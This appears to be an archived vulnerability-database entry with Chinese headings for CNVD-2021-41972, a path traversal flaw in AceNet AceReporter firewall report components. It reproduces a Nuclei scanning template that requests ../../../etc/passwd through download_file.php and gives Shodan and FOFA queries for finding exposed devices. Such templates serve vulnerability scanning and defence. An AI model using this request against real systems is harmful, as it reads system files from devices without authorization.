---
title: 'CNVD-2021-41972: AceNet AceReporter Report - Arbitrary File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AceNet AceReporter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-41972.yaml
biupoc_url: https://poc.biu.life/ti/Xkl780dDrQRpThbFUhcn5h-BAgNShlbmg_gOsPqmgfJ1Ln8-da0EEZkQAwcWQG-c4Wh16keYn7TQb-YXm_0mu2fNCtnJTEFstkEIb7oZKodAuVrHng
references:
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/AceNet-AceReporter-Report-component-Arbitrary-file-download.json
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/AceNet_AceReporter_Report_component_Arbitrary_file_download.go
- https://github.com/emadshanab/goby-poc/blob/main/AceNet_AceReporter_Report_component_Arbitrary_file_download.go
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://s4e.io/tools/acenet-acereporter-arbitrary-file-download
- https://github.com/emadshanab/Goby_POC10
---

# CNVD-2021-41972: AceNet AceReporter Report - Arbitrary File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Xkl780dDrQRpThbFUhcn5h-BAgNShlbmg_gOsPqmgfJ1Ln8-da0EEZkQAwcWQG-c4Wh16keYn7TQb-YXm_0mu2fNCtnJTEFstkEIb7oZKodAuVrHng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AceNet AceReporter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

All firewall devices that use the AceNet AceReporter report component can download arbitrary files

## PoC

```yaml
id: CNVD-2021-41972

info:
  name: AceNet AceReporter Report - Arbitrary File Download
  author: DhiyaneshDk
  severity: high
  description: |
    All firewall devices that use the AceNet AceReporter report component can download arbitrary files
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-41972
    - https://github.com/hktalent/scan4all/blob/main/lib/goby/goby_pocs/AceNet_AceReporter_Report_component_Arbitrary_file_download.txt
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-1595726841
    fofa-query: body="Login @ Reporter"
  tags: cnvd2021,cnvd,acenet,acereporter,lfi,vuln
variables:
  filename: "{{to_lower(rand_text_alpha(5))}}"

http:
  - method: GET
    path:
      - "{{BaseURL}}/view/action/download_file.php?filename=../../../../../../../../../etc/passwd&savename={{filename}}.txt"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - 'filename='
          - 'application/octet-stream'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402201ba916b0c4544103b475477e5f6a564ab8b94c92ba8c1cdcb3019cbc12547ba302207f8eb39fbad2fded34f26920ac79fd26ece02b70d94879825b5a478c877112df:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-41972-acenet-acereporter-report-arbitrary-file-download.yaml`](../../pocs/2025/2025_cnvd-2021-41972-acenet-acereporter-report-arbitrary-file-download.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-41972.yaml
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/AceNet-AceReporter-Report-component-Arbitrary-file-download.json
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/AceNet_AceReporter_Report_component_Arbitrary_file_download.go
- https://github.com/emadshanab/goby-poc/blob/main/AceNet_AceReporter_Report_component_Arbitrary_file_download.go
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://s4e.io/tools/acenet-acereporter-arbitrary-file-download
- https://github.com/emadshanab/Goby_POC10
